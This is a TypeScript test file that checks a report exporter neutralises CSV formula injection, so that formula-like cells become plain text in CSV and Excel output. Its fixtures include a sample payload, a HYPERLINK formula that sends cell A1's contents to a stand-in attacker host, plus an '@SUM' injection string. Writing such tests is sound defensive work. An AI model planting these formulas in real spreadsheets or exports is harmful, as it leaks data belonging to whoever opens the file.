import * as ExcelJS from 'exceljs';
import { csvCell, isFormulaLike } from '../../../../src/common/utils/csv.util';
import { renderCsv, renderExcel } from '../../../../src/common/utils/report-render.util';

const def = {
  title: 'Customers',
  columns: [
    { key: 'name', header: 'Name' },
    { key: 'balance', header: 'Balance', numeric: true },
  ],
  rows: [
    { name: '=HYPERLINK("http://e.vil?"&A1,"x")', balance: -12.5 },
    { name: '@SUM(1+1)', balance: 3 },
    { name: 'Acme, Inc.', balance: '-7' },
  ],
} as any;

describe('CSV formula injection', () => {
  it('flags formula-like text but not plain numbers', () => {
    expect(['=1', '+A1', '-1+1', '@x', '\t=1'].every(isFormulaLike)).toBe(true);
    expect(['-12.50', '+91', '5%', 'Acme'].some(isFormulaLike)).toBe(false);
  });

  it('csvCell prefixes then quotes', () => {
    expect(csvCell('=1+1')).toBe("'=1+1");
    expect(csvCell('=A1,"x"')).toBe(`"'=A1,""x"""`);
  });

  it('renderCsv neutralises cells and keeps numbers', () => {
    const lines = renderCsv(def).toString('utf-8').split('\r\n');
    expect(lines[1]).toBe(`"'=HYPERLINK(""http://e.vil?""&A1,""x"")",-12.50`);
    expect(lines[2]).toBe(`'@SUM(1+1),3`);
    expect(lines[3]).toBe(`"Acme, Inc.",-7`);
  });

  it('renderExcel stores such text as strings, never formulas', async () => {
    const wb = new ExcelJS.Workbook();
    await wb.xlsx.load((await renderExcel(def)) as any);
    const cells: ExcelJS.Cell[] = [];
    wb.worksheets[0].eachRow((row) => row.eachCell((c) => cells.push(c)));
    expect(cells.some((c) => c.type === ExcelJS.ValueType.Formula)).toBe(false);
    expect(cells.some((c) => String(c.value).startsWith('=HYPERLINK'))).toBe(true);
  });
});
